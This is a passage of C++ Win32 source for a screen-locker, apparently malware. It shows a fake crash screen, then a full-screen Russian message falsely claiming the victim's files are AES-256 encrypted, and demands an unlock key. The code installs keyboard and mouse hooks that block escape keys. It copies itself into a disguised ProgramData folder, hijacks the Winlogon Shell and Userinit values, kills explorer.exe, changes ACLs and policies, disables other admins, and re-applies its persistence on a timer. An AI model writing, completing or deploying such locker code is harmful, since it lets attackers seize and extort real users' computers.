// LOW-LEVEL HOOKS
// ============================================================
static void ShowWarningInternal();

static LRESULT CALLBACK LowLevelKeyboard(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && !g_Recovering)
    {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        bool down = (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN);
        if (down)
        {
            bool ctrl = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
            bool alt = (GetAsyncKeyState(VK_MENU) & 0x8000) != 0;
            bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
            DWORD vk = k->vkCode;
            bool block =
                (alt && vk == VK_F4) || (alt && vk == VK_TAB) || (alt && vk == VK_ESCAPE) ||
                (alt && vk == VK_SPACE) ||
                (ctrl && vk == VK_ESCAPE) ||
                (ctrl && shift && vk == VK_ESCAPE) ||
                (vk == VK_LWIN) || (vk == VK_RWIN);
            if (block)
            {
                BypassLog(L"key %lu", vk);
                ShowWarningInternal();
                return 1;
            }
        }
    }
    return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
}

static LRESULT CALLBACK LowLevelMouse(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && !g_Recovering)
    {
        if (wParam == WM_RBUTTONDOWN || wParam == WM_RBUTTONUP)
            return 1;
    }
    return CallNextHookEx(g_hMouseHook, nCode, wParam, lParam);
}

static void InstallHooks()
{
    g_hKeyHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboard, GetModuleHandleW(nullptr), 0);
    g_hMouseHook = SetWindowsHookExW(WH_MOUSE_LL, LowLevelMouse, GetModuleHandleW(nullptr), 0);
}

static void RemoveHooks()
{
    if (g_hKeyHook) { UnhookWindowsHookEx(g_hKeyHook); g_hKeyHook = nullptr; }
    if (g_hMouseHook) { UnhookWindowsHookEx(g_hMouseHook); g_hMouseHook = nullptr; }
}

// ============================================================
// WARNING WINDOW
// ============================================================
static LRESULT CALLBACK WarningProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        RECT rc; GetClientRect(hWnd, &rc);
        FillRect(hdc, &rc, g_hDarkRed);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, RGB(255, 255, 255));
        SelectObject(hdc, g_hConsolasMid);
        DrawTextW(hdc, L"ОБНАРУЖЕНА ПОПЫТКА ОБХОДА СИСТЕМЫ!",
            -1, &rc, DT_CENTER | DT_VCENTER | DT_WORDBREAK);
        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_KEYDOWN:
    case WM_LBUTTONDOWN:
        KillTimer(hWnd, TIMER_WARN_CLOSE);
        DestroyWindow(hWnd);
        return 0;
    case WM_TIMER:
        if (wParam == TIMER_WARN_CLOSE)
        {
            KillTimer(hWnd, TIMER_WARN_CLOSE);
            DestroyWindow(hWnd);
        }
        return 0;
    case WM_DESTROY:
        g_hWarning = nullptr;
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void ShowWarningInternal()
{
    if (g_hWarning && IsWindow(g_hWarning)) return;
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    int w = 280, h = 130;
    HWND hwnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"VantaWarn", L"",
        WS_POPUP | WS_VISIBLE,
        (sw - w) / 2, (sh - h) / 2, w, h,
        nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    if (!hwnd) return;
    g_hWarning = hwnd;
    SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    SetTimer(hwnd, TIMER_WARN_CLOSE, 3000, nullptr);
    SetForegroundWindow(hwnd);
}

// ============================================================
// LOADING WINDOW
// ============================================================
static LRESULT CALLBACK LoadingProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_CREATE:
        SetTimer(hWnd, TIMER_TYPE_CHAR, 40, nullptr);
        SetTimer(hWnd, TIMER_PROGRESS, 80, nullptr);
        return 0;
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        RECT rc; GetClientRect(hWnd, &rc);
        FillRect(hdc, &rc, g_hBlack);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, RGB(255, 0, 0));
        SelectObject(hdc, g_hConsolasBig);
        RECT tr = rc; tr.left += 60; tr.top += 60; tr.right -= 60;
        std::wstring shown = g_LoadingScript.substr(0, g_LoadingPos);
        DrawTextW(hdc, shown.c_str(), -1, &tr, DT_LEFT | DT_TOP | DT_NOCLIP);

        // blinking cursor
        static bool blink = false;
        blink = !blink;
        if (blink)
        {
            SIZE sz;
            std::wstring last;
            size_t pos = shown.rfind(L'\n');
            if (pos == std::wstring::npos) last = shown;
            else last = shown.substr(pos + 1);
            GetTextExtentPoint32W(hdc, last.c_str(), (int)last.size(), &sz);
            int cx = tr.left + sz.cx;
            int cy = tr.top + (int)(shown.size() > 0 ? 0 : 0);
            RECT cr = { cx, tr.top + sz.cy, cx + 14, tr.top + sz.cy + 22 };
            FillRect(hdc, &cr, (HBRUSH)GetStockObject(WHITE_BRUSH));
        }

        // percentage
        SetTextColor(hdc, RGB(255, 255, 255));
        SelectObject(hdc, g_hConsolasHuge);
        wchar_t pct[16]; swprintf(pct, 16, L"%d%%", g_LoadingPct);
        RECT pr = rc;
        pr.top = rc.bottom - 100;
        DrawTextW(hdc, pct, -1, &pr, DT_CENTER | DT_TOP);

        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_TIMER:
        if (wParam == TIMER_TYPE_CHAR)
        {
            if (g_LoadingPos < (int)g_LoadingScript.size()) g_LoadingPos++;
            else KillTimer(hWnd, TIMER_TYPE_CHAR);
            InvalidateRect(hWnd, nullptr, FALSE);
        }
        else if (wParam == TIMER_PROGRESS)
        {
            static int tick = 0;
            tick++;
            if (tick < 50) { g_LoadingPct += rand() % 4; if (g_LoadingPct > 99) g_LoadingPct = 99; }
            else g_LoadingPct = 100;
            InvalidateRect(hWnd, nullptr, FALSE);
            if (g_LoadingPct >= 100 && !g_LoadingDone)
            {
                g_LoadingDone = true;
                KillTimer(hWnd, TIMER_PROGRESS);
                DestroyWindow(hWnd);
            }
        }
        return 0;
    case WM_DESTROY:
        KillTimer(hWnd, TIMER_TYPE_CHAR);
        KillTimer(hWnd, TIMER_PROGRESS);
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void RunLoading(HWND* outHwnd)
{
    g_LoadingScript =
        L"CRITICAL_PROCESS_DIED\r\n"
        L"*** STOP: 0x000000EF (0xFFFFFFFFC0000005, 0xFFFFF800... )\r\n"
        L"Loading sector 0x00007FF... FAILED\r\n"
        L"Memory integrity check: FAILED at address 0xDEADBEEF\r\n"
        L"Kernel data inpage error - dumping physical memory...\r\n"
        L"SYSTEM HALTED - awaiting operator input\r\n";
    g_LoadingPos = 0;
    g_LoadingPct = 0;
    g_LoadingDone = false;

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"VantaLoad", L"",
        WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh,
        nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    *outHwnd = hwnd;
    if (hwnd)
    {
        ShowWindow(hwnd, SW_MAXIMIZE);
        SetForegroundWindow(hwnd);
    }
}

// ============================================================
// LOCKER WINDOW
// ============================================================
static void DoRecovery(); // fwd

static void CheckPassword(HWND hWnd)
{
    wchar_t buf[256]; GetWindowTextW(g_hEdit, buf, 256);
    if (wcscmp(buf, UNLOCK_PASSWORD) == 0)
    {
        g_Recovering = true;
        RemoveHooks();
        DoRecovery();
        DestroyWindow(hWnd);
    }
    else
    {
        SetWindowTextW(g_hEdit, L"");
        g_Attempts++;
        InvalidateRect(hWnd, nullptr, FALSE);
        SetTimer(hWnd, TIMER_RED_FRAME, 500, nullptr);
        BypassLog(L"wrong password, attempt %d", g_Attempts);
    }
}

static void LayoutLocker(HWND hWnd)
{
    RECT rc; GetClientRect(hWnd, &rc);
    int cw = rc.right - rc.left;
    int ch = rc.bottom - rc.top;
    int editW = 700;
    int editH = 60;
    int ex = (cw - editW) / 2;
    int ey = ch / 2 + 40;
    MoveWindow(g_hEdit, ex, ey, editW, editH, TRUE);
}

static LRESULT CALLBACK LockerProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_CREATE:
    {
        g_hLocker = hWnd;
        LayoutLocker(hWnd);
        SetTimer(hWnd, TIMER_HEAL, 4000, nullptr);
        return 0;
    }
    case WM_SIZE:
        LayoutLocker(hWnd);
        return 0;
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        RECT rc; GetClientRect(hWnd, &rc);
        FillRect(hdc, &rc, g_hBlue);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, RGB(255, 255, 255));

        int cw = rc.right;
        int ch = rc.bottom;
        int boxW = 900, boxH = 380;
        int bx = (cw - boxW) / 2, by = (ch - boxH) / 2 - 80;
        RECT box = { bx, by, bx + boxW, by + boxH };
        HPEN pen = CreatePen(PS_SOLID, 2, RGB(255, 255, 255));
        HGDIOBJ oldPen = SelectObject(hdc, pen);
        HGDIOBJ oldBrush = SelectObject(hdc, GetStockObject(NULL_BRUSH));
        Rectangle(hdc, box.left, box.top, box.right, box.bottom);
        SelectObject(hdc, oldPen); SelectObject(hdc, oldBrush);
        DeleteObject(pen);

        SelectObject(hdc, g_hConsolasHuge);
        RECT titleRc = { bx, by + 30, bx + boxW, by + 130 };
        DrawTextW(hdc, L"ВАША СИСТЕМА ЗАШИФРОВАНА", -1, &titleRc,
            DT_CENTER | DT_VCENTER | DT_SINGLELINE);

        SelectObject(hdc, g_hConsolasMid);
        RECT descRc = { bx + 30, by + 160, bx + boxW - 30, by + boxH - 30 };
        DrawTextW(hdc,
            L"Все ваши файлы зашифрованы алгоритмом AES-256.\r\n"
            L"Для восстановления доступа введите ключ разблокировки.\r\n"
            L"Попытка обхода приведёт к безвозвратной потере данных.",
            -1, &descRc, DT_CENTER | DT_TOP | DT_WORDBREAK);

        // bottom text
        wchar_t comp[256], user[256];
        DWORD csz = 256, usz = 256;
        GetComputerNameW(comp, &csz);
        GetUserNameW(user, &usz);
        wchar_t bottom[512];
        swprintf(bottom, 512, L"%s / %s / attempt %d", comp, user, g_Attempts);
        SelectObject(hdc, g_hConsolasSmall);
        SetTextColor(hdc, RGB(160, 160, 160));
        RECT brc = rc; brc.top = rc.bottom - 40;
        DrawTextW(hdc, bottom, -1, &brc, DT_CENTER | DT_TOP | DT_SINGLELINE);

        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_CTLCOLOREDIT:
    {
        HDC hdc = (HDC)wParam;
        SetTextColor(hdc, RGB(255, 255, 255));
        SetBkColor(hdc, RGB(0, 51, 160));
        return (LRESULT)g_hBlue;
    }
    case WM_TIMER:
        if (wParam == TIMER_RED_FRAME)
        {
            KillTimer(hWnd, TIMER_RED_FRAME);
            InvalidateRect(hWnd, nullptr, FALSE);
        }
        else if (wParam == TIMER_HEAL)
        {
            // self-heal
            const wchar_t* WINLOGON = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
            std::wstring shell = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", L"");
            if (_wcsicmp(shell.c_str(), g_ExePath.c_str()) != 0)
                RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Shell", g_ExePath);
            std::wstring ui = RegGetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", L"");
            if (ui.find(g_ExePath) == std::wstring::npos)
            {
                std::wstring nu = g_ExePath + L",C:\\Windows\\system32\\userinit.exe,";
                RegSetStr(HKEY_LOCAL_MACHINE, WINLOGON, L"Userinit", nu);
            }
            EnsurePersistence();
            KillProcessesByName(L"explorer.exe");
            VerifyIntegrity();
            if (GetForegroundWindow() != hWnd)
            {
                SetForegroundWindow(hWnd);
                SetWindowPos(hWnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
            }
        }
        return 0;
    case WM_CLOSE:
        if (!g_Recovering) return 0;
        break;
    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void RunLocker()
{
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        L"VantaLocker", L"",
        WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh,
        nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    if (!hwnd) return;

    g_hLocker = hwnd;
    g_hEdit = CreateWindowExW(0, L"EDIT", L"",
        WS_CHILD | WS_VISIBLE | ES_CENTER | ES_AUTOHSCROLL,
        0, 0, 700, 60, hwnd, (HMENU)1001, GetModuleHandleW(nullptr), nullptr);
    SendMessageW(g_hEdit, WM_SETFONT, (WPARAM)g_hConsolasHuge, TRUE);
    SendMessageW(g_hEdit, EM_SETLIMITTEXT, 256, 0);
    SetFocus(g_hEdit);

    ShowWindow(hwnd, SW_MAXIMIZE);
    SetForegroundWindow(hwnd);
}

// ============================================================
// WND PROC dispatcher — edit control password Enter
// ============================================================
static LRESULT CALLBACK EditSubclassProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam,
    UINT_PTR uIdSubclass, DWORD_PTR dwRefData)
{
    if (msg == WM_KEYDOWN && wParam == VK_RETURN)
    {
        CheckPassword(g_hLocker);
        return 0;
    }
    if (msg == WM_PASTE || msg == WM_COPY || msg == WM_CUT)
        return 0;
    return DefSubclassProc(hWnd, msg, wParam, lParam);
}

// ============================================================
// RECOVERY
// ============================================================
static void DoRecovery()
{
    Log(L"recovery start");
    RestoreWinlogon();
    RunHidden(L"sc.exe stop WinSvcHost");
    RunHidden(L"sc.exe delete WinSvcHost");
    wchar_t cmd[1024];
    swprintf(cmd, 1024, L"schtasks /delete /tn \"%s\" /f", TASK_ONLOGON);
    RunHidden(cmd);
    swprintf(cmd, 1024, L"schtasks /delete /tn \"%s\" /f", TASK_ONSTART);
    RunHidden(cmd);
    RegDeleteValueSafe(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", SVC_NAME);
    RestoreIfeo();
    RestorePolicies();
    RestoreAcl();
    RestoreNetworkBlock();
    RestoreHardening();
    RegDeleteKeyTreeSafe(HKEY_LOCAL_MACHINE, REG_ROOT);
    if (!g_InstallDir.empty())
    {
        std::wstring exeCopy = g_ExePath;
        RegDeleteKeyTreeSafe(HKEY_LOCAL_MACHINE, REG_ROOT);
        // schedule deletion of self after exit
        wchar_t tmp[MAX_PATH];
        GetTempPathW(MAX_PATH, tmp);
        std::wstring bat = std::wstring(tmp) + L"vanta_cleanup.bat";
        HANDLE h = CreateFileW(bat.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
            FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE)
        {
            char body[1024];
            sprintf(body,
                "@echo off\r\n"
                "timeout /t 2 /nobreak >nul\r\n"
                "del /f /q \"%ws\"\r\n"
                "rmdir /s /q \"%ws\"\r\n"
                "del /f /q \"%%~f0\"\r\n",
                exeCopy.c_str(), g_InstallDir.c_str());
            DWORD wr = 0;
            WriteFile(h, body, (DWORD)strlen(body), &wr, nullptr);
            CloseHandle(h);
            RunHidden(bat);
        }
    }
    ShellExecuteW(nullptr, L"open", L"explorer.exe", nullptr, nullptr, SW_SHOWNORMAL);
    Log(L"recovery done");
}

// ============================================================
// ENTRY
// ============================================================
static void InitPaths()
{
    wchar_t exe[MAX_PATH]; GetModuleFileNameW(nullptr, exe, MAX_PATH);
    std::wstring currentExe = exe;
    if (currentExe.find(L"\\ProgramData\\Microsoft\\") != std::wstring::npos)
    {
        // already installed
        std::wstring dir = currentExe;
        size_t pos = dir.find_last_of(L'\\');
        if (pos != std::wstring::npos) dir = dir.substr(0, pos);
        g_InstallDir = dir;
        g_ExePath = currentExe;
    }
    else
    {
        g_InstallDir = GetProgramDataDir() + L"\\Microsoft\\" + RandomName();
        g_ExePath = g_InstallDir + L"\\svc.exe";
    }
    g_LogPath = g_InstallDir + L"\\log.txt";
    g_BypassLog = g_InstallDir + L"\\bypass.log";
}

static void RegisterClasses()
{
    WNDCLASSEXW wc = { sizeof(wc) };
    wc.lpfnWndProc = LoadingProc;
    wc.hInstance = GetModuleHandleW(nullptr);
    wc.hCursor = LoadCursorW(nullptr, IDC_ARROW);
    wc.hbrBackground = g_hBlack;
    wc.lpszClassName = L"VantaLoad";
    RegisterClassExW(&wc);

    wc.lpfnWndProc = LockerProc;
    wc.hbrBackground = g_hBlue;
    wc.lpszClassName = L"VantaLocker";
    RegisterClassExW(&wc);

    wc.lpfnWndProc = WarningProc;
    wc.hbrBackground = g_hDarkRed;
    wc.lpszClassName = L"VantaWarn";
    RegisterClassExW(&wc);
}

static void CreateFonts()
{
    g_hConsolasBig = CreateFontW(-32, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasMid = CreateFontW(-28, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasSmall = CreateFontW(-18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasHuge = CreateFontW(-48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
        OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
}

int WINAPI wWinMain(HINSTANCE hInstance, HINSTANCE, PWSTR, int)
{
    srand((unsigned)GetTickCount64());
    g_hBlack = CreateSolidBrush(RGB(0, 0, 0));
    g_hBlue = CreateSolidBrush(RGB(0, 51, 160));
    g_hDarkRed = CreateSolidBrush(RGB(120, 0, 0));

    InitPaths();
    EnsureDir(g_InstallDir);
    Log(L"start %s", g_ExePath.c_str());
    VerifyIntegrity();
    InstallSelf();
    SaveHash();
    InstallPersistence();
    ReplaceWinlogon();
    KillProcessesByName(L"explorer.exe");
    RunHidden(L"taskkill /F /IM explorer.exe");
    ApplyPolicies();
    ApplyIfeo();
    ApplyAcl();
    DisableOtherAdmins();
    ApplyNetworkBlock();
    ApplyHardening();

    CreateFonts();
    RegisterClasses();
    InstallHooks();

    HWND hLoading = nullptr;
    RunLoading(&hLoading);

    // pump until loading destroyed
    MSG msg;
    while (hLoading && IsWindow(hLoading))
    {
        if (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE))
        {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        Sleep(10);
    }

    RunLocker();
    if (g_hEdit)
    {
        SetWindowSubclass(g_hEdit, EditSubclassProc, 1, 0);
        SetFocus(g_hEdit);
    }

    while (GetMessageW(&msg, nullptr, 0, 0))
    {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    RemoveHooks();
    return 0;
}
